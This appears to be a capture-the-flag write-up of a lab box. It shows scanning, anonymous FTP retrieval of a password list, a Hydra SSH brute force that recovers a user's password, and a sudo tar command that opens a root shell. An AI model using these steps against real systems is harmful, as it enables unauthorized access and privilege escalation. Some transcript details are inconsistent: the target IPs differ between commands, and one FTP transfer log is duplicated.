# BountyHacker-writeup

### Network Scan

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % nmap -A <ip>

Starting Nmap 7.991 ( https://nmap.org ) at 2026-09-20 16:53 +0100
Nmap scan report for 10.129.154.237
Host is up (0.045s latency).
Not shown: 967 filtered tcp ports (no-response), 30 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Cant get directory listing: PASV failed: 550 Permission denied.
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.132.179
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 26:88:ce:d8:69:fd:b2:7c:30:f0:4e:76:0b:cd:8d:a8 (RSA)
|   256 25:f2:c5:d3:5b:0a:f2:42:36:4e:f6:0d:c6:92:d6:43 (ECDSA)
|_  256 6c:81:db:ad:d6:b7:d0:67:06:d6:0c:3d:db:29:10:04 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 75.80 seconds
```

Nothing important found in http://<ip>, but it was found important .txt files logging anonymously with ftp:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % ftp 10.129.171.77
Connected to 10.129.171.77.
220 (vsFTPd 3.0.5)
Name (10.129.171.77:raphaelybsk): anonymous
230 Login successful.
ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-rw-r--    1 ftp      ftp           418 Jun 07  2020 locks.txt
-rw-rw-r--    1 ftp      ftp            68 Jun 07  2020 task.txt
226 Directory send OK.
ftp> get task.txt
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for task.txt (68 bytes).
WARNING! 4 bare linefeeds received in ASCII mode
File may not have transferred correctly.
226 Transfer complete.
68 bytes received in 0.0010 seconds (65.8792 kbytes/s)
ftp> get locks.txt
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for task.txt (68 bytes).
WARNING! 4 bare linefeeds received in ASCII mode
File may not have transferred correctly.
226 Transfer complete.
68 bytes received in 0.0010 seconds (65.8792 kbytes/s)
ftp> quit
221 Goodbye.

(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % cat task.txt 
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % cat locks.txt 
rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
R3DDr46ONSYndIC@Te
ReddRA60N
R3dDrag0nSynd1c4te
dRa6oN5YNDiCATE
ReDDR4g0n5ynDIc4te
R3Dr4gOn2044
RedDr4gonSynd1cat3
R3dDRaG0Nsynd1c@T3
Synd1c4teDr@g0n
reddRAg0N
REddRaG0N5yNdIc47e
Dra6oN$yndIC@t3
4L1mi6H71StHeB357
rEDdragOn$ynd1c473
DrAgoN5ynD1cATE
ReDdrag0n$ynd1cate
Dr@gOn$yND1C4Te
RedDr@gonSyn9ic47e
REd$yNdIc47e
dr@goN5YNd1c@73
rEDdrAGOnSyNDiCat3
r3ddr@g0N
ReDSynd1ca7e
```

Found the author to the task.txt file (lin), and found a .txt with possible passwords.

So I bruteforced SSH with Hydra to try to login as lin:

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % hydra -l lin -P locks.txt ssh://10.129.154.72
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-09-20 17:36:45
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 26 login tries (l:1/p:26), ~2 tries per task
[DATA] attacking ssh://10.129.154.72:22/
[22][ssh] host: 10.129.154.72   login: lin   password: **RedDr4gonSynd1cat3**
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 1 final worker threads did not complete until end.
[ERROR] 1 target did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-09-20 17:36:48
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % ssh lin@10.129.154.72
The authenticity of host 10.129.154.72 (10.129.154.72) cant be established.
ED25519 key fingerprint is: SHA256:XGcqHTww5bGJOr7iiei5ZbOQV1COoNwOLs17U0MuhF0
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.154.72' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
lin@10.129.154.72's password: 
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.15.0-139-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

Expanded Security Maintenance for Infrastructure is not enabled.

0 updates can be applied immediately.

Enable ESM Infra to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status

The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Your Hardware Enablement Stack (HWE) is supported until April 2025.
Last login: Mon Aug 11 12:32:35 2025 from 10.23.8.228
lin@ip-10-129-154-72:~/Desktop$ 
```

Now to escalate privilege, I ran linpeas and found out using `sudo -l` command that I could run the `tar` command without being root. So I looked up on https://gtfobins.org/ a command with `sudo tar` that would give me a root shell, and it was the command:

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
```
